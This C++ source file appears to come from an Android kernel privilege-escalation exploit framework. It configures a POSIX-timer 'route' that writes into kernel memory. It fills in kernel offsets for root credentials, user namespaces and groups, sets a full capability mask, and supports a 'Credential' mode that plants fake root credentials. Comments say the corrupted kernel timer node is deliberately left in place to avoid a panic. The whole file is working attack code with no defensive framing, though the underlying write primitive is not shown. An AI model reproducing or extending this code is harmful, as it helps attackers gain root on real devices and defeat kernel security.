#include "route/posix_timer_route.h"

#include "kernel/target.h"

#if defined(__ANDROID__)
#include "session/exploit_session.hpp"

#include <unistd.h>
#endif

#include <cstdint>

namespace lsprivilege::route {
    namespace {
        constexpr uint64_t kPosixTimerFullCap = 0x1ffffffffffULL;

        uint64_t image_address(uint64_t offset) noexcept {
            return static_cast<uint64_t>(kernel::KIMAGE_TEXT_BASE) + offset;
        }
    } // namespace

    bool posix_timer_geometry_valid(const profile::TargetProfile &profile) noexcept {
        const profile::kernel_offsets *values = profile.values();
        if (!values) return false;
        const profile::RouteGeometry &geometry = values->geometry;
        return geometry.ptimer_create_low.has_value() &&
               geometry.ptimer_timer_site_offset.has_value() &&
               geometry.ptimer_alloc_size.has_value() &&
               geometry.ptimer_cred_req_size.has_value() &&
               geometry.ptimer_cred_alloc_size.has_value() &&
               geometry.ptimer_task_alloc_size.has_value() &&
               geometry.ptimer_copy_process_low.has_value() &&
               geometry.ptimer_panic_on_warn.has_value() &&
               geometry.ptimer_root_user.has_value() &&
               geometry.ptimer_init_user_ns.has_value() &&
               geometry.ptimer_init_ucounts.has_value() &&
               geometry.ptimer_init_groups.has_value();
    }

    bool posix_timer_build_config(const profile::TargetProfile &profile,
                                  const memory::ResolvedAddresses &addresses,
                                  struct ptimer_config *config) noexcept {
        if (!config || !posix_timer_geometry_valid(profile)) return false;
        const profile::kernel_offsets *values = profile.values();
        const profile::RouteGeometry &geometry = values->geometry;
        (void)addresses;
        const uint64_t timer_low = geometry.ptimer_create_low.value_or(0);
        const uint64_t site_offset = geometry.ptimer_timer_site_offset.value_or(0);
        const uint32_t timer_alloc = geometry.ptimer_alloc_size.value_or(0);
        const uint32_t cred_req = geometry.ptimer_cred_req_size.value_or(0);
        const uint32_t cred_alloc = geometry.ptimer_cred_alloc_size.value_or(0);
        const uint32_t task_alloc = geometry.ptimer_task_alloc_size.value_or(0);
        const uint64_t copy_process = geometry.ptimer_copy_process_low.value_or(0);
        const uint64_t root_user = geometry.ptimer_root_user.value_or(0);
        const uint64_t init_user_ns = geometry.ptimer_init_user_ns.value_or(0);
        const uint64_t init_ucounts = geometry.ptimer_init_ucounts.value_or(0);
        const uint64_t init_groups = geometry.ptimer_init_groups.value_or(0);
        if (!timer_low || !site_offset || !timer_alloc || !cred_req || !cred_alloc ||
            !task_alloc || !copy_process || !root_user || !init_user_ns ||
            !init_ucounts || !init_groups) {
            return false;
        }
        config->timer_site_low21 = timer_low;
        config->timer_site_static = image_address(site_offset);
        config->timer_alloc_size = timer_alloc;
        config->cred_req_size = cred_req;
        config->cred_alloc_size = cred_alloc;
        config->task_alloc_size = task_alloc;
        config->copy_process_low21 = copy_process;
        config->image_base = static_cast<uint64_t>(kernel::KIMAGE_TEXT_BASE);
        config->root_user_off = root_user;
        config->init_user_ns_off = init_user_ns;
        config->init_ucounts_off = init_ucounts;
        config->init_groups_off = init_groups;
        config->slide = 0;
        config->fullcap = kPosixTimerFullCap;
        /* The core pins its trigger threads to CPU 2 and reads that CPU's
         * raw trace buffer; the config must name the same CPU. */
        config->cpu = 2;
        return true;
    }

#if defined(__ANDROID__)
    namespace {
        void fill_runtime_symbols(const profile::TargetProfile &profile,
                                  struct ptimer_config *config) noexcept {
            (void)profile;
            config->slide = ptimer_slide();
        }
    } // namespace
#endif

    int32_t PosixTimerRoute::prepare() noexcept {
#if defined(__ANDROID__)
        if (!request_) {
            status = {.code = ROUTE_UNSUPPORTED};
            return -1;
        }
        if (!ptimer_ready()) {
            status = {.code = ROUTE_DIRTY_FAILURE};
            return -1;
        }
        return 0;
#else
        status = {.code = ROUTE_UNSUPPORTED};
        return -1;
#endif
    }

    RouteStatus PosixTimerRoute::execute() {
#if defined(__ANDROID__)
        if (!request_) {
            status = {.code = ROUTE_UNSUPPORTED};
            return status;
        }
        int32_t fake = 0;
        if (request_->mode == memory::WriteMode::Credential) {
            fake = 1;
        } else if (request_->mode != memory::WriteMode::Zero) {
            status = {.code = ROUTE_UNSUPPORTED, .step = 1};
            return status;
        }
        struct ptimer_config config{};
        if (!posix_timer_build_config(session::g_exploit_session.profile,
                                      session::g_exploit_session.addresses, &config)) {
            status = {.code = ROUTE_DIRTY_FAILURE, .step = 2};
            return status;
        }
        fill_runtime_symbols(session::g_exploit_session.profile, &config);
        if (ptimer_write(&config, static_cast<uint64_t>(request_->target), fake) == 0) {
            /* The stale timerqueue node cannot be disarmed: userspace is
             * consistent, the kernel side is deliberately not reclaimed. */
            status = {.code = ROUTE_OK, .userspace_clean = 1, .kernel_disarmed = 0};
        } else {
            status = {.code = ROUTE_DIRTY_FAILURE, .userspace_clean = 1,
                      .kernel_disarmed = 0};
        }
        return status;
#else
        status = {.code = ROUTE_UNSUPPORTED};
        return status;
#endif
    }

    void PosixTimerRoute::disarm() noexcept {
        /* Deliberately empty: reaping the stale node can panic the kernel. */
    }

    void PosixTimerRoute::destroy() noexcept {
        /* The core keeps its owned pages/sockets until process exit. */
    }

    RouteStatus do_posix_timer_write_route(const memory::WriteRequest *request) {
        PosixTimerRoute route(request);
        return run_route_lifecycle(route);
    }
} // namespace lsprivilege::route
